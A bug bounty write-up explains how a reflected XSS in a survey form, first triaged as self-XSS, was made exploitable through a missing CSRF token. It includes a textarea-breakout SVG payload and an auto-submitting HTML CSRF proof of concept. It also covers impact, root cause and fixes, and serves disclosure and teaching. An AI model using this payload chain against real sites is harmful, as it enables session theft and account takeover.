# From self-XSS to an accepted report: how a missing CSRF token changed the triage

| | |
|---|---|
| Type | Reflected XSS (a self-XSS made real with CSRF) |
| Program | A VDP on HackerOne; the name is not published |
| Severity | 4.7 - Medium |
| Status | Triaged |

## Summary

A feedback form sent the user's input straight back into a `<textarea>` in the HTML, with no encoding. On its own that is self-XSS: the user types the payload themselves. The first triage reply said exactly that, and asked for proof that the payload could arrive without the victim typing it.

The endpoint had no CSRF token. So any page on the internet could send the POST and place the payload for the victim. That is what got the report accepted.

## Setup

- A feedback (survey) page on a subdomain of the target.
- A POST with `multipart/form-data` and a set of `sg_*` fields: session id, survey id, page id.
- Question fields are named `sgE-<survey>-<page>-<question>`, and the value you send comes back inside the HTML response.

> Host name, path and sensitive values are replaced here. Field names and the request shape are unchanged.

## Step 1: break out of the textarea

One question field, `sgE-<survey>-1-15`, renders inside a `<textarea>` with no HTML encoding. Closing the tag and adding an SVG handler was enough:

```
XSSS</textarea> <sVg/onload=alert(1337)>
```

Steps:

1. Open the feedback page.
2. Put the payload in the field.
3. Catch the POST in Burp Suite and send it to Repeater.
4. Forward it, then show the response in the browser.
5. The alert fired.

No login is needed for the reflection, and it happens in the response body itself, not in a redirect or a fragment.

## Step 2: the first reply, "this is self-XSS"

Triage said the issue was self-XSS, not directly exploitable, and no different from asking the user to paste JavaScript into the console. They asked, in plain words, for a working proof of concept where the victim does not enter the payload.

The ask was clear: the sink exists, now the delivery.

## Step 3: the endpoint had no CSRF token

The POST carried no anti-CSRF token, the session id travelled in the body (`sg_sessionid`), and nothing tied the request to a trusted origin. So any site could make the request.

That means the payload does not have to come from the victim. It comes from the attacker's page, and the response runs in the target's origin.

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CSRF POST Request</title>
</head>
<body>
    <form id="csrfForm" action="https://target.com/<survey-endpoint>" method="POST" enctype="multipart/form-data">
        <input type="hidden" name="sg_navchoice" value="">
        <input type="hidden" name="sg_currentpageid" value="1">
        <input type="hidden" name="sg_surveyident" value="<survey-id>">
        <input type="hidden" name="sg_sessionid" value="<session-id>">
        <input type="hidden" name="sg_high_contrast" value="false">
        <input type="hidden" name="sg_cint_panelist" value="">
        <input type="hidden" name="sg_interactionlevel" value="0">
        <input type="hidden" name="sg_interactionlevel_sig" value="origin-0">
        <input type="hidden" name="sgE-<survey>-1-8" value="xss">
        <input type="hidden" name="sgE-<survey>-1-9" value="xss">
        <input type="hidden" name="sgE-<survey>-1-15" value="xss</textarea><svg/onload=prompt(1337)>">
        <input type="hidden" name="sgE-<survey>-1-13" value="xss">
        <input type="hidden" name="sGizmoSubmitButton" value="Submit">
    </form>
    <script>
        document.getElementById("csrfForm").submit();
    </script>
</body>
</html>
```

Save it as an `.html` file and open it. The browser sends the POST cross-site on its own. The response renders in the target's origin and the script runs there. One page visit is the whole interaction.

## Timeline

- 24 Dec 2024: report sent.
- 26 Dec 2024: triage replied with self-XSS and asked for more evidence.
- 13 Jan 2025: sent the CSRF chain with the HTML PoC file.
- 15 Jan 2025: validated, severity 4.7 Medium, moved to program review.
- 7 Feb 2025: Triaged.

## Impact

JavaScript running in the target's origin means:

- Session and cookies can be stolen, which leads to account takeover.
- Actions can be performed as the victim.
- The user can be sent to a site the attacker controls.
- The feedback content itself can be controlled.

## Root cause and fix

Cause: user input reaches HTML without encoding, and the request that carries it has no CSRF protection. Either one alone lowers the impact; together they make the sink reachable from anywhere on the internet.

Fix, in order:

1. HTML-encode every output: `<`, `>`, `"`, `'`, `&`.
2. Add a CSRF token and check `Origin`/`Referer` on state-changing requests, and keep the session id out of hidden fields.
3. Add a CSP that blocks inline script and event handlers.
4. Do not trust any `sg_*` field the client can set.

## Lessons

- "self-XSS" describes the delivery, not the sink. Ask: can I deliver the payload? If the request has no CSRF protection, the answer is usually yes.
- A missing CSRF token lifts every reflection on that endpoint from "needs the victim's cooperation" to "needs one visit".
- Triage notes are a spec. When the analyst tells you exactly what evidence they need, produce it instead of arguing.
